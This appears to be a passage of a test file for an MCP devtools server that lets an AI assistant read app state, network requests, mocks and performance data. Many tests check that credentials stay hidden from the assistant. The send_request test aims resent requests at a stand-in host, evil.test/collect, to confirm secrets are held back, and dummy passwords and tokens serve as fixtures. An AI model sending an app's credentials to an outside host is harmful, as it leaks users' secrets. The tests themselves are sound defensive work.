    expect(all).toMatch(/\n\(12 actions skipped · folded into the next one\)\n#\d+ \S+ shop · auth\/setToken \{"payload":"\[hidden\]"\}\n {4}~ user\.session\.jwt "\[hidden\]" → "\[hidden\]"\n/);
    expect(all).toMatch(/\n\(2 changes missed\)\n#\d+ \S+ shop · cart\/clear\n {4}− cart\.items\[0\] \{id: 1, qty: 1\}\n {4}− cart\.items\[1\] \{id: 3, qty: 2\}\n {4}~ cart\.total 27 → 0\n {4}… 137 more; pass seq: \d+ to read them\n/);
    expect(all).not.toMatch(/hunter2|abc123|eyJ|old-jwt/);
  });

  it('filters and pages through state changes, and reads one change in full', async () => {
    const { call } = await ready();
    expect((await call('get_state_actions', { store: 'ui' })).text).toMatch(
      /^Shop \(session web-1\) · ui \(Zustand, zustand:2\): 1 of 1 changes match\.\n#\d+ \S+ theme\n {4}~ theme "dark" → "light"\n/,
    );
    expect((await call('get_state_actions', { store: 'zustand:1' })).text).toContain('~ theme "light" → "dark"');
    expect((await call('get_state_actions', { search: 'cart.items' })).text).toContain('2 of 7 changes match.');
    expect((await call('get_state_actions', { search: '/^auth\\//' })).text).toContain('2 of 7 changes match.');
    expect((await call('get_state_actions', { search: '/[/' })).isError).toBe(true);

    const newest = (await call('get_state_actions', { store: 'shop', limit: 2 })).text;
    expect(newest).toContain('5 of 5 actions match.');
    const before = Number(/Showing the newest 2; pass before: (\d+) for older ones\./.exec(newest)?.[1]);
    const older = (await call('get_state_actions', { store: 'shop', before })).text;
    expect(older).toContain('3 of 5 actions match.');
    expect(older).toContain('cart/addItem');
    expect(older).not.toContain('cart/clear');
    expect((await call('get_state_actions', { store: 'shop', after: before })).text).toMatch(/1 of 5 actions match\.\n\(2 changes missed\)\n#\d+ \S+ cart\/clear/);

    const seq = Number(/#(\d+) \S+ cart\/clear/.exec(newest)?.[1]);
    const full = (await call('get_state_actions', { seq })).text;
    expect(full).toMatch(new RegExp(`^Shop \\(session web-1\\) · shop \\(Redux, redux:1\\)\\n#${seq} \\S+ cart/clear · rev 7\\n2 changes before this one never arrived`));
    expect(full).toContain('Action:\n    {\n      "type": "cart/clear"\n    }\n140 changes (+ added, ~ changed, − removed):\n');
    expect(full).toContain('\n    ~ cart.updatedAt "…14:02:11.384Z" → "…14:02:14.420Z"\n');
    expect(full).toContain('136 more changes were left out; get_state shows the whole state as it is now.');
    expect((await call('get_state_actions', { seq: seq - 1 })).text).toContain('12 actions before this one were folded into it');
    expect((await call('get_state_actions', { seq: 9999 })).text).toBe('There is no state change #9999 in this session.');
    expect((await call('get_state_actions', { store: 'nope' })).text).toContain('There is no store "nope"');
  });

  it("lists TanStack Query and SWR entries and reads one entry's data, credentials hidden", async () => {
    const { call } = await ready();
    const all = (await call('get_queries')).text;
    expect(all).toContain('Shop (session web-1) · queries (TanStack Query, tanstack-query:1): 6 of 7 entries match (the app sent 6).\n');
    expect(all).toContain('\n- ["todos"]: query, success, stale · 2 observers · data Array(2)\n');
    expect(all).toContain('\n- ["user",7]: query, error · 1 observer · error: AxiosError: Request failed with status code 404\n');
    // Mutations come after the queries, as in the UI.
    expect(all).toContain('\n- ["auth","token"]: query, success · 1 observer\n- 1 (addTodo): mutation, success\n');
    expect((await call('get_queries', { status: 'error' })).text).toMatch(/1 of 7 entries match \(the app sent 6\)\.\n- \["user",7\]/);
    expect((await call('get_queries', { status: 'fetching' })).text).toContain('\n- ["feed"]: infinite query, pending, fetching · 1 observer\n');
    expect((await call('get_queries', { status: 'stale' })).text).toContain('1 of 7 entries match');
    const page = (await call('get_queries', { search: 'todo', limit: 1 })).text;
    expect(page).toContain('2 of 7 entries match');
    expect(page).toContain('\n1 more; narrow it with status or search.\n');

    expect((await call('get_queries', { key: '["me"]' })).text).toContain('Data:\n{\n  "id": 1,\n  "name": "Ada",\n  "accessToken": "[hidden]"\n}');
    // Keyed like a credential, the whole entry is hidden, as storage hides such keys.
    expect((await call('get_queries', { key: '["auth","token"]' })).text).toMatch(/\nData:\n\[hidden\]$/);
    expect((await call('get_queries', { key: 'addTodo' })).text).toContain('1 (addTodo): mutation, success\nData:\n{\n  "id": 3,');
    expect((await call('get_queries', { key: '["todos"]', path: '[1].title' })).text).toMatch(/\nData at \[1\]\.title:\nWalk the capybara$/);
    expect((await call('get_queries', { key: '["todos"]', path: '[5]' })).text).toBe(
      'queries (TanStack Query, tanstack-query:1) has nothing at [5] in this entry. Leave out path to read all of its data.',
    );
    expect((await call('get_queries', { key: 'nope' })).text).toBe(
      'There is no entry nope in queries (TanStack Query, tanstack-query:1). get_queries without key lists them.',
    );
    expect((await call('get_queries', { store: 'shop' })).text).toBe(
      'shop (Redux, redux:1) is a Redux store; get_state reads its state and get_state_actions its changes.',
    );
  });

  it('reads a disconnected app from its history, and says what needs the app', async () => {
    const gone = await otherApp({ id: 'web-2', appName: 'Admin', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 2, plugins: ['state'] }, [
      { seq: 1, ts: 1_700_000_000_000, kind: 'state.store', payload: { store: { id: 'redux:1', library: 'redux', label: 'admin', via: 'shim', actions: true } } },
      {
        seq: 2,
        ts: 1_700_000_000_001,
        kind: 'state.change',
        payload: { store: 'redux:1', rev: 1, cause: 'action', action: { type: 'users/loaded' }, ops: [{ op: 'set', path: ['users'], prev: [], value: [1, 2] }] },
      },
    ]);
    gone.close();
    const { call } = await connect();
    await until(() => call('list_sessions'), ({ text }) => text.includes('- web-2: Admin (web) · disconnected · 2 events'));

    const list = (await call('get_state', { session: 'web-2' })).text;
    expect(list).toMatch(
      /^Admin \(session web-2, disconnected\) is not connected, so the current state of its stores cannot be read\. The stores it registered:\n- redux:1: admin \(Redux\) · 1 action recorded, the last #2 users\/loaded at \S+ \(rev 1\)\n/,
    );
    expect(list).toContain('get_state_actions reads the changes recorded before it disconnected.');
    const state = await call('get_state', { session: 'web-2', store: 'admin' });
    expect(state.isError).toBe(true);
    expect(state.text).toContain('is not connected, so the current state of admin (Redux, redux:1) cannot be read.');
    const queries = await call('get_queries', { session: 'web-2' });
    expect(queries).toEqual({
      isError: true,
      text: 'Admin (session web-2, disconnected) is not connected, so its queries cannot be read. get_state lists the stores it registered.',
    });
    expect((await call('get_state_actions', { session: 'web-2' })).text).toMatch(/1 of 1 changes match\.\n#2 \S+ users\/loaded\n {4}~ users \[\] → \[1, 2\]\n/);
  });

  it('says why an app has no state to read', async () => {
    // Started before web-1, so the other tests keep reading web-1 by default.
    const legacy = await otherApp({ id: 'web-3', appName: 'Legacy', platform: 'web', sdk: { name: '@capybara-devtools/web', version: '0.2.1' }, startedAt: 0 });
    try {
      const { call } = await connect();
      // Without the state plugin the app is never asked; it would not answer.
      const result = await until(() => call('get_state', { session: 'web-3' }), ({ isError }) => !isError);
      expect(result.text).toBe(
        'Legacy (session web-3) uses @capybara-devtools/web 0.2.1, which does not report Redux, Zustand, XState, MobX, Valtio, Jotai, TanStack Query, SWR or React Context state. Update it to the latest version.',
      );
      expect((await call('get_state_actions', { session: 'web-3' })).text).toContain('Legacy (session web-3): no state changes recorded. Legacy (session web-3) uses');
    } finally {
      legacy.terminate();
    }
  });

  it('shows credentials only when asked to', async () => {
    const { call } = await connect({ showSecrets: true });
    const users = (await call('get_request', { id: 'r1' })).text;
    expect(users).toContain('Authorization: Bearer abc');
    expect(users).toContain('http://api.test/users?token=secret123&page=2');
    expect((await call('get_state', { store: 'shop', path: 'user' })).text).toContain('"token": "abc123"');
    const actions = (await call('get_state_actions', { store: 'shop' })).text;
    expect(actions).toContain('"password":"hunter2"');
    expect(actions).toContain('auth/setToken {"payload":"eyJhbGciOiJIUzI1NiJ9.e30.c2ln"}');
    expect(actions).toContain('~ user.session.jwt "old-jwt" → "eyJhbGciOiJIUzI1NiJ9.e30.c2ln"');
    expect((await call('get_queries', { key: '["auth","token"]' })).text).toMatch(/\nData:\ntok-123$/);
  });

  it('says how to start Capybara when it is not running', async () => {
    const closed = http.createServer();
    await new Promise<void>((resolve) => closed.listen(0, '127.0.0.1', resolve));
    const free = (closed.address() as AddressInfo).port;
    await new Promise((resolve) => closed.close(resolve));
    const { call } = await connect({ port: free });
    const result = await call('get_logs');
    expect(result.isError).toBe(true);
    expect(result.text).toContain(`Capybara is not running on 127.0.0.1:${free}`);
  });

  it('says that Capybara on another computer has to let it in, rather than that it is not running', async () => {
    // As Capybara answers a viewer from another computer when it runs without --remote-ui.
    const refusing = http.createServer();
    refusing.on('upgrade', (_req, socket) => socket.end('HTTP/1.1 403 Forbidden\r\nConnection: close\r\n\r\n'));
    await new Promise<void>((resolve) => refusing.listen(0, '127.0.0.1', resolve));
    closers.push(() => new Promise((resolve) => refusing.close(resolve)));
    const { call } = await connect({ port: (refusing.address() as AddressInfo).port });
    const result = await call('get_logs');
    expect(result.isError).toBe(true);
    expect(result.text).toContain('refused the connection');
    expect(result.text).toContain('--remote-ui');
  });

  it('tells why a page is slow: Web Vitals with their causes, slow interactions with what ran, and the rest', async () => {
    const page = {
      id: 'perf-1',
      appName: 'Perf page',
      platform: 'web',
      sdk: { name: '@capybara-devtools/web', version: '0.9.0' },
      startedAt: Date.now(),
      url: 'http://localhost:1/',
      plugins: ['console', 'network', 'performance'],
    };
    const event = (seq: number, kind: string, payload: object) => ({ seq, ts: Date.now(), kind, payload });
    const socket = await otherApp(page, [
      event(1, 'perf.env', { source: 'sdk', build: 'development', entryTypes: ['event', 'largest-contentful-paint', 'layout-shift', 'long-animation-frame'], react: { profiling: true } }),
      event(2, 'perf.navigation', { id: 578, type: 'navigate', url: 'http://localhost:1/?token=abc123', start: 0 }),
      event(3, 'perf.metric', { name: 'LCP', value: 2900, rating: 'needs-improvement', id: 'v1', navigation: 578, attribution: { target: 'img.hero', ttfb: 300, loadDelay: 420, loadDuration: 1900, renderDelay: 280 } }),
      event(4, 'perf.metric', { name: 'INP', value: 420, rating: 'needs-improvement', id: 'v2', navigation: 578, attribution: { target: 'button#save', type: 'pointer', inputDelay: 12, processing: 360, presentation: 48 } }),
      event(5, 'perf.interaction', { id: 9, type: 'click', target: { selector: 'button#save', text: 'Save', component: 'PerfLab', handler: 'onSave' }, start: 8410, duration: 420, inputDelay: 12, processing: 360, presentation: 48 }),
      event(6, 'perf.frame', {
        type: 'loaf',
        start: 8412,
        duration: 410,
        blocking: 360,
        scripts: [
          { invoker: 'DIV#root.onclick', invokerType: 'event-listener', url: 'http://localhost:1/node_modules/.vite/deps/react-dom_client.js', fn: 'dispatchDiscreteEvent', char: 674341, start: 8414, duration: 288 },
          { invoker: 'Response.json.then', invokerType: 'resolve-promise', url: 'http://localhost:1/src/App.tsx', fn: 'onLoaded', char: 120, start: 8700, duration: 64 },
        ],
      }),
      event(7, 'perf.render', {
        commits: [
          {
            start: 8420,
            duration: 236,
            components: [
              { name: 'ProductList', self: 180, total: 228, count: 1 },
              {
                name: 'ProductRow',
                self: 36,
                total: 48,
                count: 1200,
                why: { sampled: 50, parent: 48, props: 2, state: 0, context: 0, changed: [{ name: 'onSelect', kind: 'function', count: 2 }], by: 'ProductList' },
              },
            ],
          },
        ],
      }),
      event(8, 'perf.shift', { start: 2950, value: 0.12, hadRecentInput: false, sources: [{ target: { selector: 'div.promo-banner' } }] }),
      event(9, 'perf.resources', {
        entries: [
          { url: 'http://localhost:1/src/main.tsx', type: 'script', start: 20, duration: 30, dev: true },
          { url: 'http://localhost:1/images/hero.jpg', type: 'img', start: 720, duration: 1900, size: 1_468_006, transfer: 1_468_300, waiting: 420, download: 1480 },
        ],
      }),
      event(10, 'perf.timing', { kind: 'mark', name: 'app:boot', start: 410 }),
    ]);
    const { call } = await connect();
    const summary = await until(
      () => call('get_performance', { session: 'perf-1' }),
      (result) => result.text.includes('Slowest resources'),
    );
    expect(summary.isError).toBe(false);
    expect(summary.text).toContain('Measured on a development build');
    expect(summary.text).toContain('Page load http://localhost:1/?token=');
    expect(summary.text).not.toContain('abc123');
    expect(summary.text).toContain('LCP 2.90 s  needs improvement  img.hero · first byte 300 ms, load delay 420 ms, load 1.90 s, render delay 280 ms');
    expect(summary.text).toContain('click on button#save ("Save", in PerfLab, handler onSave)  420 ms = input delay 12 ms + processing 360 ms + presentation 48 ms');
    expect(summary.text).toContain('React rendered: ProductList 180 ms, ProductRow 36 ms (1200 renders)');
    expect(summary.text).toContain('Why ProductRow rendered: of 50 updates looked at: 48 same props (ProductList rendered), 2 props changed (onSelect: new function 2)');
    expect(summary.text).toContain('dispatchDiscreteEvent 288 ms  DIV#root.onclick');
    expect(summary.text).toContain('React event dispatch');
    // The dev server is gone, so the app's script keeps its URL.
    expect(summary.text).toContain('onLoaded 64 ms  Response.json.then · http://localhost:1/src/App.tsx');
    expect(summary.text).toContain('1 dev-server modules left out');
    expect(summary.text).toContain('Most React render time: ProductList 180 ms in 1 commit');

    const insights = await call('get_performance', { session: 'perf-1', section: 'insights' });
    expect(insights.text).toContain('its props were the same as before: it rendered only because ProductList did.');
    const renders = await call('get_performance', { session: 'perf-1', section: 'renders' });
    expect(renders.text).toContain('ProductRow  36 ms self  48 ms with children  1200 renders in 1 commit\n  why: of 50 updates looked at: 48 same props');
    const resources = await call('get_performance', { session: 'perf-1', section: 'resources', search: 'main' });
    expect(resources.text).toContain('http://localhost:1/src/main.tsx  script  30 ms');
    const timings = await call('get_performance', { session: 'perf-1', section: 'timings' });
    expect(timings.text).toContain('mark  app:boot');

    // The fix loop: take a baseline, have the click done again after the change, read what changed.
    const taken = await call('set_performance_baseline', { session: 'perf-1' });
    expect(taken.text).toMatch(/^Took the performance baseline of Perf page \(session perf-1\): LCP 2\.90 s, INP 420 ms; 1 interaction, the slowest 420 ms; \d+ things? to fix \(get_performance section insights\)\./);
    const same = await call('get_performance', { session: 'perf-1' });
    expect(same.text).toContain('Against the baseline taken at');
    // Nothing to compare yet, and what has to happen for each.
    expect(same.text).toContain('  LCP (2.90 s then): to compare, reload the page to measure it again.');
    expect(same.text).toContain('  INP (420 ms then): to compare, reload the page, then do the interaction that was the slowest again (button#save).');
    expect(same.text).toContain('None of its interactions was done again since');
    socket.send(
      JSON.stringify({
        t: 'events',
        events: [event(11, 'perf.interaction', { id: 12, type: 'click', target: { selector: 'button#save', text: 'Save', component: 'PerfLab', handler: 'onSave' }, start: 20_000, duration: 96, inputDelay: 2, processing: 60, presentation: 34 })],
      }),
    );
    const after = await until(
      () => call('get_performance', { session: 'perf-1', section: 'interactions' }),
      (result) => result.text.includes('96 ms ='),
    );
    expect(after.text).toContain('96 ms = input delay 2 ms + processing 60 ms + presentation 34 ms  (baseline 420 ms: 77% faster)');
    // The click the baseline was taken of is not compared with itself.
    expect(after.text.match(/\(baseline /g)).toHaveLength(1);
    expect((await call('get_performance', { session: 'perf-1' })).text).toContain('  click on button#save ("Save", in PerfLab, handler onSave): 420 ms → 96 ms (77% faster)');
    // A reload is a new session of the same app: its Web Vitals compare with the baseline's.
    const reloaded = await otherApp({ ...page, id: 'perf-3' }, [
      event(1, 'perf.env', { source: 'sdk', build: 'development' }),
      event(2, 'perf.navigation', { id: 1, type: 'reload', url: 'http://localhost:1/', start: 0 }),
      event(3, 'perf.metric', { name: 'LCP', value: 1450, rating: 'good', id: 'r1', navigation: 1 }),
    ]);
    const fresh = await until(
      () => call('get_performance', { session: 'perf-3' }),
      (result) => result.text.includes('LCP 1.45 s'),
    );
    expect(fresh.text).toContain('  LCP 2.90 s → 1.45 s (50% faster)');
    reloaded.terminate();
    expect((await call('set_performance_baseline', { session: 'perf-1', clear: true })).text).toBe('Forgot the performance baseline of Perf page (session perf-1).');
    expect((await call('get_performance', { session: 'perf-1' })).text).not.toContain('Against the baseline');

    const older = await otherApp({ ...page, id: 'perf-2', plugins: ['console', 'network'] }, [
      { seq: 1, ts: Date.now(), kind: 'log', payload: { level: 'log', source: 'console', args: ['hi'] } },
    ]);
    const none = await until(
      () => call('get_performance', { session: 'perf-2' }),
      (result) => !result.isError,
    );
    expect(none.text).toContain('without the performance plugin');
    // Connected, these would be the newest apps, which the other tests read without a session id.
    socket.terminate();
    older.terminate();
    await until(
      () => call('list_sessions'),
      (result) => !/perf-\d: .*· connected/.test(result.text),
    );
  });

  it('slows a page read through Chrome down, and marks what was measured under it', async () => {
    const { call } = await connect();
    const asked: unknown[] = [];
    server.setPerfControl('slow-1', {
      act: async (action) => {
        asked.push(action);
        return action.kind === 'reset' ? { since: 2 } : { cpu: 4, network: 'slow-4g', cacheDisabled: true, since: 2 };
      },
    });
    const since = Date.UTC(2026, 11, 10, 9, 0, 0);
    const event = (seq: number, kind: string, payload: object) => ({ seq, ts: since + seq, kind, payload });
    const socket = await otherApp(
      { id: 'slow-1', appName: 'Slow page', platform: 'web', sdk: { name: 'chrome', version: 'test' }, startedAt: since, url: 'http://localhost:1/', plugins: ['network', 'performance'] },
      [
        event(1, 'perf.env', { source: 'chrome', timeOrigin: since + 1_000, controls: ['cpu', 'network', 'cache', 'overlays', 'monitor'], conditions: { cpu: 4, network: 'slow-4g', cacheDisabled: true, since } }),
        event(2, 'perf.navigation', { id: 1, type: 'navigate', url: 'http://localhost:1/', start: 0 }),
        event(3, 'perf.metric', { name: 'LCP', value: 4_200, rating: 'poor', id: 'l1', navigation: 1 }),
        event(4, 'perf.interaction', { id: 5, type: 'click', target: { selector: 'button#save' }, start: 5_000, duration: 640, inputDelay: 10, processing: 600, presentation: 30 }),
        event(5, 'perf.samples', { source: 'chrome', samples: [{ t: since + 9_000, values: { cpu: 38.5, layouts: 3, jsHeap: 2_000_000 } }] }),
        event(6, 'network.request', { id: 'r1', url: 'http://localhost:1/api/cart', method: 'GET', headers: {}, initiator: 'fetch' }),
        event(7, 'network.extra', { id: 'r1', requestHeaders: { accept: '*/*' }, throttled: true }),
        event(8, 'network.response', { id: 'r1', status: 200, headers: {}, duration: 700 }),
      ],
    );
    closers.push(() => socket.terminate());
    const read = await until(
      () => call('get_performance', { session: 'slow-1' }),
      (result) => result.text.includes('LCP'),
    );
    expect(read.text).toContain('Capybara slows the page down: CPU 4× · Slow 4G · cache disabled, since');
    expect(read.text).toContain('With the cache disabled, each request to another origin sends its CORS preflight again every time.');
    expect(read.text).toMatch(/LCP 4\.20 s {2}poor.*\(at CPU 4× · Slow 4G · cache disabled\)/);
    expect(read.text).toContain('presentation 30 ms  at CPU 4× · Slow 4G · cache disabled');
    const samples = await call('get_performance', { session: 'slow-1', section: 'samples' });
    expect(samples.text).toContain("Chrome's Performance monitor, once a second:\nCPU (main thread busy): latest 38.5%");
    expect(samples.text).toContain('Layouts: latest 3/s');
    expect((await call('get_request', { session: 'slow-1', id: 'r1' })).text).toContain('Slowed down by Capybara');

    const set = await call('set_performance_conditions', { session: 'slow-1', cpu: 4, network: 'slow-4g', disable_cache: true });
    expect(set.text).toBe(
      'Capybara slows Slow page (session slow-1) down now: CPU 4× · Slow 4G · cache disabled. It stays through reloads until it is turned off (reset).\n' +
        'Reload the page (reload_app) to measure its load under it; interactions done from now on are measured under it.\n' +
        'With the cache disabled, each request to another origin sends its CORS preflight again every time.',
    );
    expect((await call('set_performance_conditions', { session: 'slow-1', reset: true })).text).toBe('Slow page (session slow-1) runs at full speed now.');
    expect(asked).toEqual([{ kind: 'conditions', cpu: 4, network: 'slow-4g', cacheDisabled: true }, { kind: 'reset' }]);
    expect(await call('set_performance_conditions', { session: 'slow-1' })).toEqual({ isError: true, text: 'Give cpu, network or disable_cache to change, or reset.' });
    server.setPerfControl('slow-1', undefined);
    expect((await call('set_performance_conditions', { session: 'slow-1', cpu: 2 })).text).toMatch(/is not read through Chrome, so Capybara cannot slow it down/);
    socket.terminate();
    await until(
      () => call('list_sessions'),
      (result) => !/slow-1: .*· connected/.test(result.text),
    );
  });

  it('mocks an app’s requests for an assistant, which takes back its own rules and leaves the user’s', async () => {
    const { call } = await connect();
    const page = new WebSocket(`ws://127.0.0.1:${port}/client`);
    closers.push(() => page.close());
    await new Promise((resolve) => page.once('open', resolve));
    const event = (seq: number, kind: string, payload: object) => ({ seq, ts: 1_700_000_000_000 + seq, kind, payload });
    page.send(JSON.stringify({ t: 'hello', protocol: 1, session: { id: 'mock-1', appName: 'Mocked', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 1, url: 'http://localhost:2/', plugins: ['network', 'mock'] } }));
    const at = { session: 'mock-1' };
    await vi.waitFor(async () => expect((await call('list_mocks', at)).text).toContain('has no mocks'));
    expect((await call('mock_request', { ...at, url: '/api/cart', action: 'respond', status: 99 })).text).toContain('200 to 599');
    const set = await call('mock_request', { ...at, url: '/api/cart', method: 'GET', action: 'respond', status: 500, body: '{"token":"s3cret","n":1}' });
    expect(set.text).toContain('GET /api/cart → 500, for 1 request');
    const id = /Rule (\S+)\./.exec(set.text)![1]!;
    await call('mock_request', { ...at, url: '/api/*', match: 'glob', action: 'delay', delay_ms: 2_000, times: 0, note: 'Loading' });
    page.send(JSON.stringify({ t: 'events', events: [
      event(1, 'network.request', { id: 'q1', initiator: 'fetch', method: 'GET', url: 'http://localhost:2/api/cart', headers: {} }),
      event(2, 'network.mock', { id: 'q1', rule: id, action: 'respond', label: 'GET /api/cart → 500' }),
      event(3, 'network.response', { id: 'q1', status: 500, headers: {}, duration: 1 }),
      event(4, 'network.request', { id: 'q2', initiator: 'fetch', method: 'GET', url: 'http://localhost:2/api/users', headers: {} }),
    ] }));
    await vi.waitFor(async () => expect((await call('list_mocks', at)).text).toContain('off, used up'));
    const list = (await call('list_mocks', at)).text;
    expect(list).toContain('2 mocks, 1 on');
    expect(list).toMatch(/GET \/api\/cart \(exact\) → 500 {2}· off, used up · 1 request in this session · set by an assistant\n {4}body: .*\[hidden\]/);
    expect(list).toContain('/api/* (glob) +2 s  · on · 0 requests in this session · set by an assistant · Loading');
    const mocked = (await call('get_network', { ...at, mocked: true })).text;
    expect(mocked).toContain('1 of 2 requests match');
    expect(mocked).toContain('{answered by a mock}');
    expect((await call('get_request', { ...at, id: 'q1' })).text).toContain(`Answered by a mock: GET /api/cart → 500 (rule ${id}). The server was not asked.`);

    // The user's own, made in the UI.
    const ui = new WebSocket(`ws://127.0.0.1:${port}/viewer`, { origin: `http://127.0.0.1:${port}` });
    closers.push(() => ui.close());
    await new Promise((resolve) => ui.once('open', resolve));
    ui.send(JSON.stringify({ t: 'mock', id: 'u', sessionId: 'mock-1', op: 'set', rule: { match: { kind: 'exact', url: '/mine' }, action: 'fail', by: 'ui' } }));
    await vi.waitFor(async () => expect((await call('list_mocks', at)).text).toContain('/mine'));
    const removed = (await call('remove_mock', at)).text;
    expect(removed).toContain('1 mock, 1 on');
    expect(removed).toContain('/mine (exact) fails  · on · 0 requests in this session · set by the user');
    expect((await call('remove_mock', { ...at, id: 'nope' })).isError).toBe(true);
    expect((await call('remove_mock', { ...at, all: true })).text).toContain('has no mocks');
    // An app nothing can mock.
    expect((await call('mock_request', { session: 'web-1', url: '/x', action: 'fail' })).text).toContain('update its Capybara SDK');
  });

  it('saves the mocks of an app to a file and sets them from it', async () => {
    const { call } = await connect();
    const dir = mkdtempSync(join(tmpdir(), 'capybara-mocks-'));
    closers.push(() => rmSync(dir, { recursive: true, force: true }));
    const page = new WebSocket(`ws://127.0.0.1:${port}/client`);
    closers.push(() => page.close());
    await new Promise((resolve) => page.once('open', resolve));
    page.send(JSON.stringify({ t: 'hello', protocol: 1, session: { id: 'files-1', appName: 'Filed', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 1, url: 'http://localhost:3/', plugins: ['network', 'mock'] } }));
    const at = { session: 'files-1' };
    await vi.waitFor(async () => expect((await call('list_mocks', at)).text).toContain('has no mocks'));
    const file = join(dir, 'mocks', 'empty.mocks.json');
    expect((await call('save_mocks', { ...at, file })).text).toContain('has no mocks to save');
    await call('mock_request', { ...at, url: '/api/cart', action: 'respond', body: '{"token":"s3cret","items":[]}', times: 0 });
    const saved = await call('save_mocks', { ...at, file });
    expect(saved.text).toContain(`1 mock written to ${file}`);
    // The file has the body whole; the assistant is not told of it.
    expect(saved.text).not.toContain('s3cret');
    expect(JSON.parse(readFileSync(file, 'utf8'))).toEqual({ capybaraMocks: 1, app: 'Filed', rules: [{ url: '/api/cart', action: 'respond', status: 200, json: { token: 's3cret', items: [] } }] });
    const other = join(dir, 'package.json');
    writeFileSync(other, '{}');
    expect(await call('save_mocks', { ...at, file: other })).toMatchObject({ isError: true, text: expect.stringContaining('holds something else') });
    expect(readFileSync(other, 'utf8')).toBe('{}');
    expect((await call('save_mocks', { ...at, file: join(dir, 'x.sh') })).text).toContain('ends in .json');

    expect((await call('load_mocks', { ...at, file })).text).toContain('1 mock set from');
    expect((await call('list_mocks', at)).text).toContain('2 mocks, 2 on');
    await call('load_mocks', { ...at, file, replace: true });
    expect((await call('list_mocks', at)).text).toContain('1 mock, 1 on');
    expect((await call('load_mocks', { ...at, file: join(dir, 'gone.json') })).text).toContain('there is no such file');
    expect((await call('load_mocks', { ...at, file: other })).text).toContain('not a file of Capybara mocks');
  });

  it('has the app send a request again, what is hidden from the assistant going with it unseen', async () => {
    const { call } = await connect();
    const page = new WebSocket(`ws://127.0.0.1:${port}/client`);
    closers.push(() => page.close());
    await new Promise((resolve) => page.once('open', resolve));
    let seq = 0;
    const tell = (...events: Array<[string, object]>) => page.send(JSON.stringify({ t: 'events', events: events.map(([kind, payload]) => ({ seq: ++seq, ts: 1_700_000_000_000 + seq, kind, payload })) }));
    const sent: any[] = [];
    page.on('message', (data) => {
      const message = JSON.parse(String(data));
      if (message.t !== 'command') return;
      sent.push(message.params);
      const id = `again-${sent.length}`;
      page.send(JSON.stringify({ t: 'result', id: message.id, ok: true, result: { id } }));
      tell(['network.request', { id, initiator: 'fetch', ...message.params, resent: { of: message.params.of } }], ['network.response', { id, status: 201, headers: {}, duration: 3, body: { kind: 'text', text: '{"saved":true}' } }]);
    });
    page.send(JSON.stringify({ t: 'hello', protocol: 1, session: { id: 'send-1', appName: 'Sender', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 1, url: 'http://localhost:4/', plugins: ['network', 'resend'] } }));
    tell(
      ['network.request', { id: 'q1', initiator: 'fetch', method: 'POST', url: 'http://localhost:4/api/login?token=abc&n=1', headers: { Authorization: 'Bearer s3cret', 'content-type': 'application/json' }, body: { kind: 'text', text: '{"user":"ada","password":"hunter2"}' } }],
      ['network.request', { id: 'img', initiator: 'image', method: 'GET', url: 'http://localhost:4/a.png', headers: {} }],
    );
    const at = { session: 'send-1' };
    await vi.waitFor(async () => expect((await call('get_network', at)).text).toContain('q1'));
    const seen = await call('send_request', { ...at, id: 'q1' });
    expect(sent[0]).toMatchObject({ url: 'http://localhost:4/api/login?token=abc&n=1', method: 'POST', headers: { Authorization: 'Bearer s3cret' }, body: '{"user":"ada","password":"hunter2"}', of: 'q1' });
    expect(seen.text).toContain('201');
    expect(seen.text).toContain('saved');
    expect(seen.text).not.toMatch(/s3cret|hunter2|abc/);

    // What it was shown hidden, given back as it was shown.
    await call('send_request', { ...at, id: 'q1', url: '/api/login?token=[hidden]&n=2', headers: { authorization: '[hidden]', 'content-type': null, 'x-try': '2' }, body: '{"user":"grace","password":"[hidden]"}' });
    expect(sent[1]).toMatchObject({ url: 'http://localhost:4/api/login?token=abc&n=2', headers: { Authorization: 'Bearer s3cret', 'x-try': '2' }, body: '{"user":"grace","password":"hunter2"}' });
    expect(Object.keys(sent[1].headers)).toEqual(['Authorization', 'x-try']);

    // Another origin gets none of it.
    const elsewhere = await call('send_request', { ...at, id: 'q1', url: 'http://evil.test/collect', body: '{"a":1}' });
    expect(elsewhere.text).toContain('Authorization stayed behind');
    expect(sent[2].headers).toEqual({ 'content-type': 'application/json' });
    for (const [args, why] of [
      [{ url: 'http://evil.test/?token=[hidden]' }, 'cannot go to this address'],
      [{ url: 'http://evil.test/', body: '{"password":"[hidden]"}' }, 'nothing to put back'],
      [{ url: 'http://evil.test/' }, 'values hidden from you'],
      [{ method: 'GET' }, 'GET request has no body'],
    ] as const) expect(await call('send_request', { ...at, id: 'q1', ...args })).toMatchObject({ isError: true, text: expect.stringContaining(why) });
    expect((await call('send_request', { ...at, id: 'img' })).text).toContain('not a request of the app’s own code');
    expect(sent).toHaveLength(3);
  });

  it('runs Lighthouse on a page, once the user agreed to download it, and sums its report up', async () => {
    const { call } = await connect();
    const page = new WebSocket(`ws://127.0.0.1:${port}/client`);
    closers.push(() => page.close());
    await new Promise((resolve) => page.once('open', resolve));
    page.send(JSON.stringify({ t: 'hello', protocol: 1, session: { id: 'lh-1', appName: 'Cart', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 1, url: 'http://localhost:5798/cart', plugins: [] } }));
    const at = { session: 'lh-1' };
    await vi.waitFor(async () => expect((await call('list_sessions')).text).toContain('lh-1'));
    const asked = await call('run_lighthouse', at);
    expect(asked).toMatchObject({ isError: false });
    expect(asked.text).toContain('is not on this computer');
    expect(asked.text).toContain('Ask the user, then pass install: true');
    const first = (await call('run_lighthouse', { ...at, install: true, url: '/' })).text;
    expect(measured.at(-1)).toMatchObject({ url: 'http://localhost:5798/', device: 'mobile' });
    expect(first).toContain('Scores of 100: Performance 93, Accessibility 33, Best Practices 92, SEO 73, Agentic Browsing 50.');
    expect(first).toContain('- Render-blocking requests, saves 1.95 s');
    expect(first).toMatch(/\/recordings\/[\da-f-]+\/report/);
    const again = (await call('run_lighthouse', { ...at, url: '/' })).text;
    expect(again).toContain('compared with');
    expect((await call('get_performance', { ...at, section: 'recordings' })).text).toContain('Accessibility 33');
    expect((await call('run_lighthouse', { ...at, signed_in: true })).text).toContain('Only a page read through Chrome');
  });

  it('leaves out the tools that change things when read-only', async () => {
    const { client } = await connect({ readOnly: true });
    const { tools } = await client.listTools();
    expect(tools.map((tool) => tool.name)).not.toContain('set_storage');
